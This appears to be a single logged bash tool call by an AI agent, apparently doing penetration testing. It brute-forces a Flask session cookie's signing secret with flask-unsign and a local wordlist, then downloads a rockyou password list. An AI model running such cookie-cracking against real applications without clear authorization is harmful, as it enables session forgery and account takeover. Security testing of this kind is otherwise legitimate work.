# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0,1","command":"flask-unsign --unsign --cookie 'eyJ1c2VyX2lkIjoxMDAzMn0.aw0fTQ.mq7GbaKMm6zmPjTu0bAf-UNIIiI' --wordlist /tmp/pentest/secrets.txt 2\u003e\u00261 | tail -3\necho '---try downloading small rockyou subset---'\ncurl -sL --max-time 60 -o /tmp/pentest/rockyou_small.txt https://raw.githubusercontent.com/zacheryph/concise-encoding/master/wordlists/rockyou-top1000000.txt 2\u003e\u00261 || echo dl_fail\nls -la /tmp/pentest/ 2\u003e/dev/null","timeout":120},"identifier":"crack_and_fetch_wordlist"}
```

